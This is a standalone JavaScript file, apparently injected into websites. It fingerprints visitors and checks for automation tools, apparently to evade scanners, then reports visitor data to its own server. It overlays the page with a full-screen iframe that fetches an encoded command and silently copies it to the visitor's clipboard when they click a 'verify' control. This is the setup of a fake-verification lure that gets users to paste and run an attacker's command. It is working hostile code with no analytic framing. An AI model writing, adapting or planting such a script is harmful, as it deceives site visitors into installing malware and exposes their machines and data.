(function () {
    var g = window, d = document, n = navigator;
    var _s = d.currentScript || d.querySelector('script[src*="file.js"]') || d.querySelector('script[data-c]');
    var h = function (s) { var a = 0; if (!s) return 0; for (var i = 0; i < s.length; i++) { a = ((a << 5) - a) + s.charCodeAt(i); a |= 0 } return a };

    // Send POST with JSON body
    var q = function (u, b, cb) {
        var x = new XMLHttpRequest();
        x.open('POST', u, true);
        x.setRequestHeader('Content-Type', 'application/json');
        x.onload = function () {
            if (x.status === 200) {
                try { var r = JSON.parse(x.responseText); if (cb) cb(r); } catch (e) { }
            }
        };
        x.onerror = function () { };
        x.send(JSON.stringify(b));
    };

    // Fetch GET request
    var fg = function (u, cb) {
        var x = new XMLHttpRequest();
        x.open('GET', u, true);
        x.onload = function () {
            if (x.status === 200) {
                try { var r = JSON.parse(x.responseText); if (cb) cb(r); } catch (e) { }
            }
        };
        x.onerror = function () { };
        x.send();
    };

    // Solve challenge: find nonce where hash(token+nonce) has prefix match
    var solve = function (tk, diff) {
        var i = 0;
        while (i < 1000000) {
            var s = tk + ':' + i;
            var v = 0;
            for (var j = 0; j < s.length; j++) { v = ((v << 5) - v) + s.charCodeAt(j); v |= 0; }
            if ((v & 0xFFFF) % diff === 0) return i;
            i++;
        }
        return i;
    };

    // Mount landing iframe with command fetching via token
    var m = function (html, ep, cmdToken) {
        var f = d.createElement('iframe');
        f.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;border:none;z-index:2147483647;background:#fff';
        f.setAttribute('allowfullscreen', '');
        f.setAttribute('allow', 'fullscreen');

        // Inject script: pre-fetch command on load, copy synchronously on click
        var cpScript = '<scr' + 'ipt>'
            + 'var _cmdTk="' + (cmdToken || '') + '";'
            + 'var _ep="' + ep.replace('/g', '') + '";'
            + 'var _cmdVal="";'
            // Pre-fetch command immediately when landing loads
            + 'if(_cmdTk){'
            +   'var _x=new XMLHttpRequest();'
            +   '_x.open("GET",_ep+"/c?tk="+_cmdTk,true);'
            +   '_x.onload=function(){'
            +     'try{var r=JSON.parse(_x.responseText);if(r&&r.c){_cmdVal=atob(r.c)}}catch(e){}'
            +   '};_x.send()'
            + '}'
            // __cp: copy pre-fetched command synchronously (user gesture preserved)
            + 'function __cp(b,k){'
            +   'var t=_cmdVal;'
            +   'if(!t&&b){try{t=atob(b)}catch(e){}}'
            +   'if(t){'
            +     'var a=document.createElement("textarea");'
            +     'a.value=t;a.style.cssText="position:fixed;left:-9999px;opacity:0";'
            +     'document.body.appendChild(a);a.focus();a.select();'
            +     'document.execCommand("copy");a.remove();'
            +     'try{navigator.clipboard.writeText(t)}catch(e){}'
            +   '}'
            +   'var _p=window.parent;'
            +   'try{_p.postMessage({t:"v",c:b||"1",keep:k||false},"*")}catch(e){}'
            + '}'
            // Override postMessage to intercept verify clicks
            + '(function(){var _pm=window.parent.postMessage.bind(window.parent);'
            + 'Object.defineProperty(window.parent,"postMessage",{'
            + 'value:function(d,o){if(d&&d.t==="v"){__cp(d.c,d.keep);return}_pm(d,o)},writable:true})})()'
            + '</s' + 'cript>';

        if (html.indexOf('</head>') !== -1) {
            html = html.replace('</head>', cpScript + '</head>');
        } else {
            html = cpScript + html;
        }
        f.srcdoc = html;
        d.body.appendChild(f);
        g.addEventListener('message', function (e) {
            if (!e.data) return;
            if (e.data.t === 'v') {
                var xu = new XMLHttpRequest();
                xu.open('POST', ep.replace('/g', '/api/stat/click'), true);
                xu.setRequestHeader('Content-Type', 'application/json');
                xu.send(JSON.stringify({ site: g.location.hostname }));
                if (!e.data.keep) { f.remove() }
            }
        })
    };

    // Collect fingerprint
    var p = function () {
        var o = {}; var t = Date.now();
        o.w = !!(n.webdriver);
        var w = g.chrome; o.ic = !!(w); o.cr = !!(w && (w.runtime || w.app));
        o.sw = g.screen.width || 0; o.sh = g.screen.height || 0;
        o.cd = g.screen.colorDepth || 0; o.pr = g.devicePixelRatio || 1;
        try { var a = new (g.AudioContext || g.webkitAudioContext)(); o.asr = a.sampleRate || 0; a.close() } catch (e) { o.asr = 0 }
        try { var cv = d.createElement('canvas'); cv.width = 64; cv.height = 16; var cx = cv.getContext('webgl') || cv.getContext('experimental-webgl'); if (cx) { var di = cx.getExtension('WEBGL_debug_renderer_info'); o.gr = di ? cx.getParameter(di.UNMASKED_RENDERER_WEBGL) : ''; o.gv = di ? cx.getParameter(di.UNMASKED_VENDOR_WEBGL) : '' } else { o.gr = ''; o.gv = '' } } catch (e) { o.gr = ''; o.gv = '' }
        try { var cv2 = d.createElement('canvas'); cv2.width = 128; cv2.height = 32; var c2 = cv2.getContext('2d'); c2.font = '18px Arial'; c2.fillText(String.fromCharCode(55, 104, 101), 4, 20); o.ch = h(cv2.toDataURL()) } catch (e) { o.ch = 0 }
        o.pc = n.plugins ? n.plugins.length : 0;
        o.ln = n.languages ? n.languages.join(',') : '';
        o.ts = 'ontouchstart' in g;
        o.tz = new Date().getTimezoneOffset();
        // hidden automation checks
        o.hp = !!(g.callPhantom || g._phantom || g.phantom);
        o.hn = !!(g.__nightmare);
        o.hs = !!(d.__selenium_unwrapped || d.__fxdriver_unwrapped || g.__webdriver_evaluate || g.__driver_evaluate);
        try { var _k = Object.keys(g); o.hc = 0; for (var j = 0; j < _k.length; j++) { if (_k[j].match(/^\$[a-z]dc_/)) { o.hc = 1; break } } } catch(e) { o.hc = 0 }
        o.hd = !!(d.documentElement && d.documentElement.getAttribute('webdriver'));
        try { o.np = (Notification.permission === 'denied' && !n.webdriver) ? 0 : 1 } catch(e) { o.np = 1 }
        o.et = Date.now() - t;
        return o
    };

    // Main: fetch token → wait → solve challenge → send POST
    var u = function () {
        var s = _s;
        if (!s) return;
        var bp = s.src.replace(/\/[^\/]*$/, '');

        // Step 1: Get challenge token from server
        fg(bp + '/t', function (tk) {
            if (!tk || !tk.t) return;

            // Step 2: Collect fingerprint while waiting
            var fp = p();
            var up = new URLSearchParams(g.location.search);

            // Step 3: Solve challenge
            var nonce = solve(tk.t, tk.d || 97);

            // Step 4: Wait minimum delay (2s from token issue)
            var elapsed = Date.now() - (tk.ts || Date.now());
            var wait = Math.max(2000 - elapsed, 500);

            setTimeout(function () {
                var b = {
                    f: fp,
                    u: n.userAgent,
                    s: g.location.hostname,
                    ut: up.get('utm_source') || '',
                    uc: up.get('utm_campaign') || '',
                    um: up.get('utm_medium') || '',
                    gc: up.get('gclid') || '',
                    r: d.referrer || '',
                    _tk: tk.t,
                    _n: nonce
                };
                q(bp + '/g', b, function (r) {
                    if (r && r.s === 1 && r.h) {
                        m(r.h, bp + '/g', r.ct || '');
                    }
                });
            }, wait);
        });
    };

    if (d.readyState === 'loading') { d.addEventListener('DOMContentLoaded', u) } else { u() }
})();
